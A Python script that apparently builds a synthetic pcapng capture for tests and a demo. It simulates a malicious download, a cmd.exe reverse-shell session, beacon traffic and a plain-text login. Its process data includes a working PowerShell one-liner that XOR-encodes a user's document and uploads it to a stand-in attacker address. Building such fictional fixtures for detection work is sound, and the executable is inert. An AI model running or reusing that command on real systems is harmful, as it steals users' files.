"""Builds a small fictional capture for the tests and the demo. Every name, address, and payload is made up.
The "malware" is a harmless block of zero bytes with a program's header, and nothing in it can run.

    python make_capture.py demo.pcapng
"""
import gzip
import struct
import sys

T0 = 1_798_000_000.0  # December 2026
VICTIM, EVIL, DNS_IP, SITE = "192.168.50.20", "203.0.113.77", "192.168.50.1", "198.51.100.10"


def pad(b):
    return b + b"\0" * (-len(b) % 4)


def opt(code, v):
    return struct.pack("<HH", code, len(v)) + pad(v)


def block(kind, body):
    n = len(body) + 12
    return struct.pack("<II", kind, n) + body + struct.pack("<I", n)


def ip4(s):
    return bytes(map(int, s.split(".")))


def fake_exe(n=6000):
    b = bytearray(n)
    b[:2], b[60:64], b[128:132] = b"MZ", struct.pack("<I", 128), b"PE\0\0"
    return bytes(b)


class Builder:
    def __init__(self):
        self.out = [block(0x0A0D0D0A, struct.pack("<IHHq", 0x1A2B3C4D, 1, 0, -1) + opt(3, b"Test OS") + opt(0, b"")),
                    block(1, struct.pack("<HHI", 1, 0, 0) + opt(2, b"eth0") + opt(9, b"\x09") + opt(0, b""))]
        self.t, self.seq, self.port = 0.0, {}, 50000

    def process(self, pid, name, path="", cmd="", ppid=None, user="", start=None):
        o = opt(2, name.encode()) + opt(3, path.encode()) + opt(4, cmd.encode())
        o += opt(5, struct.pack("<I", ppid)) if ppid is not None else b""
        o += opt(7, user.encode()) + (opt(9, struct.pack("<Q", int((T0 + start) * 1e9))) if start is not None else b"") + opt(0, b"")
        e = struct.pack("<I", pid) + o
        self.out.append(block(0x0BAD, struct.pack("<III", 32622, 3, len(e)) + pad(e)))

    def raw(self, frame, pid=None):
        n = int((T0 + self.t) * 1e9)
        o = opt(8, struct.pack("<II", pid, 1)) + opt(0, b"") if pid else b""
        self.out.append(block(6, struct.pack("<IIIII", 0, n >> 32, n & 0xffffffff, len(frame), len(frame)) + pad(frame) + o))
        self.t += 0.001

    def ip(self, a, z, proto, body, pid=None):
        h = struct.pack(">BBHHHBBH", 0x45, 0, 20 + len(body), 1, 0, 64, proto, 0) + ip4(a) + ip4(z)
        self.raw(b"\x02\0\0\0\0\x01" + b"\x02\0\0\0\0" + ip4(a)[3:] + b"\x08\0" + h + body, pid)

    def udp(self, a, sp, z, dp, body, pid=None):
        self.ip(a, z, 17, struct.pack(">HHHH", sp, dp, 8 + len(body), 0) + body, pid)

    def dns(self, name, addr, pid=None):
        self.port = self.port + 1 if self.port < 65000 else 50001
        q = b"".join(bytes([len(x)]) + x.encode() for x in name.split(".")) + b"\0" + struct.pack(">HH", 1, 1)
        self.udp(VICTIM, self.port, DNS_IP, 53, struct.pack(">HHHHHH", 7, 0x100, 1, 0, 0, 0) + q, pid)
        self.udp(DNS_IP, 53, VICTIM, self.port, struct.pack(">HHHHHH", 7, 0x8180, 1, 1, 0, 0) + q + b"\xc0\x0c" + struct.pack(">HHIH", 1, 1, 60, 4) + ip4(addr), pid)

    def seg(self, a, z, flags, body=b"", pid=None, seq=None):
        s = self.seq.get((a, z), 0) if seq is None else seq
        self.ip(a[0], z[0], 6, struct.pack(">HHIIBBHHH", a[1], z[1], s & 0xffffffff, self.seq.get((z, a), 0) & 0xffffffff, 0x50, flags, 64240, 0, 0) + body, pid)
        if seq is None:
            self.seq[a, z] = s + len(body) + (1 if flags & 3 else 0)

    def tcp(self, server, port, turns, pid=None, isn=1000, answer=True):
        """turns: [(0 for client or 1 for server, bytes)]"""
        self.port = self.port + 1 if self.port < 65000 else 50001
        a, z = (VICTIM, self.port), (server, port)
        self.seq[a, z], self.seq[z, a] = isn, 9000
        self.seg(a, z, 2, pid=pid)
        if not answer:
            return
        self.seg(z, a, 0x12, pid=pid)
        for side, b in turns:
            x, y = (a, z) if side == 0 else (z, a)
            for i in range(0, len(b), 1400):
                self.seg(x, y, 0x18, b[i:i + 1400], pid)
        self.seg(a, z, 0x11, pid=pid)

    def save(self, path):
        with open(path, "wb") as f:
            f.write(b"".join(self.out))


def hello(name):
    n = name.encode()
    sni = struct.pack(">HBH", len(n) + 3, 0, len(n)) + n
    ex = struct.pack(">HH", 0, len(sni)) + sni + struct.pack(">HHHH", 10, 4, 2, 29) + struct.pack(">HHBB", 11, 2, 1, 0)
    b = b"\x03\x03" + b"\1" * 32 + b"\0" + struct.pack(">HHH", 4, 0x1301, 0x1302) + b"\1\0" + struct.pack(">H", len(ex)) + ex
    b = b"\1" + struct.pack(">I", len(b))[1:] + b
    return b"\x16\x03\x01" + struct.pack(">H", len(b)) + b


def demo():
    c = Builder()
    c.process(4120, "browser.exe", r"C:\Program Files\Browser\browser.exe", "browser.exe", 900, r"DEMO-PC\sam", -300)
    for i in range(12):
        c.t = 1 + i * 2.3
        c.dns("news%d.example.com" % i, SITE, 4120)
        c.tcp(SITE, 443, [(0, hello("news%d.example.com" % i)), (1, b"\x17\x03\x03" + b"\x99" * 3000)], 4120)
    c.t = 31
    c.dns("free-coupons.example", EVIL, 4120)
    exe = fake_exe()
    c.tcp(EVIL, 8088, [(0, b"GET /get/CouponPrinter.exe HTTP/1.1\r\nHost: free-coupons.example:8088\r\nUser-Agent: DemoBrowser/1.0\r\n\r\n"),
                       (1, b"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: %d\r\n\r\n" % len(exe) + exe)], 4120)
    c.t = 44
    c.process(7316, "CouponPrinter.exe", r"C:\Users\sam\Downloads\CouponPrinter.exe", r"C:\Users\sam\Downloads\CouponPrinter.exe", 4120, r"DEMO-PC\sam", 43.5)
    c.tcp("192.168.50.66", 7777, [(1, struct.pack("<I", 6000) + exe), (0, bytes(range(256)) * 4)], 7316)
    c.t = 60
    c.process(7402, "cmd.exe", r"C:\Windows\System32\cmd.exe", "cmd.exe /q", 7316, r"DEMO-PC\sam", 59.8)
    c.tcp("192.168.50.66", 7778, [(0, b"Microsoft Windows [Version 10.0.19045.1]\r\n\r\nC:\\Users\\sam\\Downloads>"), (1, b"whoami\r\n"),
                                  (0, b"whoami\r\ndemo-pc\\sam\r\n\r\nC:\\Users\\sam\\Downloads>"), (1, b"hostname\r\n"), (0, b"hostname\r\nDEMO-PC\r\n\r\nC:\\Users\\sam\\Downloads>")], 7402)
    c.t = 72
    c.process(3300, "explorer.exe", r"C:\Windows\explorer.exe", r"C:\Windows\explorer.exe", 3200, r"DEMO-PC\sam", -900)
    c.tcp("192.168.50.66", 7777, [(1, bytes(range(255, 0, -1))), (0, b"\x91\x07\xee" * 40)], 3300)
    c.t = 75
    ps = r"powershell -Command $k=[Text.Encoding]::ASCII.GetBytes('demo'); $d=[IO.File]::ReadAllBytes('C:\Users\sam\Documents\recipes.txt'); " \
         r"for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i] -bxor $k[$i % $k.Length]}; (New-Object Net.WebClient).UploadData('http://203.0.113.77:9443/drop','POST',$d)"
    c.process(8204, "powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", ps, 8811, r"DEMO-PC\sam", 74.6)
    loot = bytes(b ^ b"demo"[i % 4] for i, b in enumerate(b"Grandma's secret soup recipe\n" * 20))
    c.tcp(EVIL, 9443, [(0, b"POST /drop HTTP/1.1\r\nHost: 203.0.113.77:9443\r\nContent-Length: %d\r\n\r\n" % len(loot) + loot), (1, b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n")], 8204)
    for i in range(8):
        c.t = 80 + i * 10
        c.tcp(EVIL, 9001, [(0, b"\x05ping%d" % i), (1, b"\x02ok")], 7316)
    c.t = 170
    form = b"username=sam&password=NotReal1%21"
    c.tcp(SITE, 80, [(0, b"POST /login HTTP/1.1\r\nHost: intranet.example\r\nContent-Length: %d\r\n\r\n" % len(form) + form)], 4120)
    return c


if __name__ == "__main__":
    demo().save(sys.argv[1] if len(sys.argv) > 1 else "demo.pcapng")
